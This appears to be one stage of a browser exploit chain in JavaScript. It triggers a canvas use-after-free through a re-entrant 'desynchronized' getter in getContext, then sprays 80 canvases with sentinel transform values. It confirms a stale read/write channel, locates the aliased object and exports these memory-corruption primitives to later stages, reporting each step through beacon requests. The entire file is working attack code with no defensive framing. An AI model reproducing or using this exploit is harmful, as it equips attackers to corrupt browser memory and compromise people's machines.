/* p575b-canvasboot.js — C2c: canvas UAF at PARSE TIME (p553 conditions).
   Loaded via document.write during page parse; runs synchronously in the
   early-load heap where the 768B same-type reclaim was measured (p553,
   2026-10-26 / 2026-11-08). Exposes window.__p575bCanvas state for the
   main probe's F3/F4. Beacons: async only (Image), same as p553. */
(function(){
  function b(m){try{new Image().src='/beacon/P575B-'+encodeURIComponent(m)+'?t='+Date.now()+'&cb=1';}catch(e){}}

  var canvas=document.createElement('canvas');
  canvas.width=1;canvas.height=1;
  document.body.appendChild(canvas);

  var inner=null,getterFired=0;
  var opts={};
  Object.defineProperty(opts,'desynchronized',{get:function(){
    getterFired++;
    if(getterFired===1)inner=canvas.getContext('2d');
    return false;
  },enumerable:true});

  var outer=null;
  try{outer=canvas.getContext('2d',opts);}catch(e){b('F2-CB-CTX-ERR');window.__p575bCanvasOK=false;return;}
  if(outer===inner||!inner){b('F2-CB-PATCHED');window.__p575bCanvasOK=false;return;}

  /* sentinels: tiny NORMALS (hi32 in [0x00100000,0x0010FFFF]) — both
     dwords <= 0x10FFFF, oracle-legible, FTZ/DAZ-safe */
  function pairToF64(lo32,hi32){
    var bb=new ArrayBuffer(8),u8=new Uint8Array(bb),f64=new Float64Array(bb);
    u8[0]=lo32&0xFF;u8[1]=(lo32>>>8)&0xFF;u8[2]=(lo32>>>16)&0xFF;u8[3]=(lo32>>>24)&0xFF;
    u8[4]=hi32&0xFF;u8[5]=(hi32>>>8)&0xFF;u8[6]=(hi32>>>16)&0xFF;u8[7]=(hi32>>>24)&0xFF;
    return f64[0];
  }
  function f64ToPair(n){
    var bb=new ArrayBuffer(8),f64=new Float64Array(bb),u8=new Uint8Array(bb);
    f64[0]=n;
    var lo=(u8[0]|(u8[1]<<8)|(u8[2]<<16)|(u8[3]<<24))>>>0;
    var hi=(u8[4]|(u8[5]<<8)|(u8[6]<<16)|(u8[7]<<24))>>>0;
    return [lo,hi];
  }
  var PAIRS=[[0x000D4321,0x00100000],[0x000D8765,0x00100001],
             [0x000D1111,0x00100002],[0x000D2222,0x00100003],
             [0x000D3333,0x00100004],[0x000D4444,0x00100005]];
  var SFV=[];for(var pi=0;pi<PAIRS.length;pi++)SFV.push(pairToF64(PAIRS[pi][0],PAIRS[pi][1]));

  /* spray: 80 same-type canvases, p553 count */
  var sprayCtx=[],retained=[canvas,outer,inner];
  for(var i=0;i<80;i++){
    var c=document.createElement('canvas');c.width=1;c.height=1;
    var ctx=c.getContext('2d');
    if(ctx){ctx.setTransform(SFV[0],SFV[1],SFV[2],SFV[3],SFV[4],SFV[5]);sprayCtx.push(ctx);retained.push(c,ctx);}
  }
  b('F2-CB-SPRAYED-n='+sprayCtx.length);

  /* channel check */
  var m=null;
  try{m=inner.getTransform();}catch(e){b('F2-CB-READ-ERR');window.__p575bCanvasOK=false;return;}
  if(!m){b('F2-CB-READ-FAIL');window.__p575bCanvasOK=false;return;}
  var ma=f64ToPair(m.a),mb=f64ToPair(m.b);
  var match=(ma[0]===PAIRS[0][0]&&ma[1]===PAIRS[0][1]&&mb[0]===PAIRS[1][0]&&mb[1]===PAIRS[1][1]);
  b('F2-CB-CHANNEL-'+(match?'OK':'MISS-a='+m.a.toExponential(3)+',b='+m.b.toExponential(3)));
  if(!match){window.__p575bCanvasOK=false;return;}

  /* write via stale + alias find */
  var WLO=0x000DCAFE,WHI=0x00100007;
  var WF=pairToF64(WLO,WHI);
  try{inner.setTransform(WF,SFV[1],SFV[2],SFV[3],SFV[4],SFV[5]);}catch(e){b('F2-CB-WRITE-ERR');window.__p575bCanvasOK=false;return;}
  var m2=null;try{m2=inner.getTransform();}catch(e){}
  var wok=false;
  if(m2){var w2=f64ToPair(m2.a);wok=(w2[0]===WLO&&w2[1]===WHI);}
  b('F2-CB-WRITE-'+(wok?'OK':'MISS'));

  var aliasIdx=-1;
  for(var j=0;j<sprayCtx.length;j++){
    try{var sm=sprayCtx[j].getTransform();if(sm){var sa2=f64ToPair(sm.a);if(sa2[0]===WLO&&sa2[1]===WHI){aliasIdx=j;break;}}}catch(e){}
  }
  b('F2-CB-ALIAS-'+(aliasIdx>=0?('FOUND-idx='+aliasIdx+'-BIDIR-1'):'NONE'));

  /* export for F3/F4 in the main probe */
  window.__p575bCanvasOK=true;
  window.__p575bCanvas={
    inner:inner,outer:outer,sprayCtx:sprayCtx,retained:retained,
    aliasIdx:aliasIdx,aliasCtx:(aliasIdx>=0?sprayCtx[aliasIdx]:null),
    SFV:SFV,PAIRS:PAIRS,pairToF64:pairToF64,f64ToPair:f64ToPair,
    WLO:WLO,WHI:WHI
  };
})();
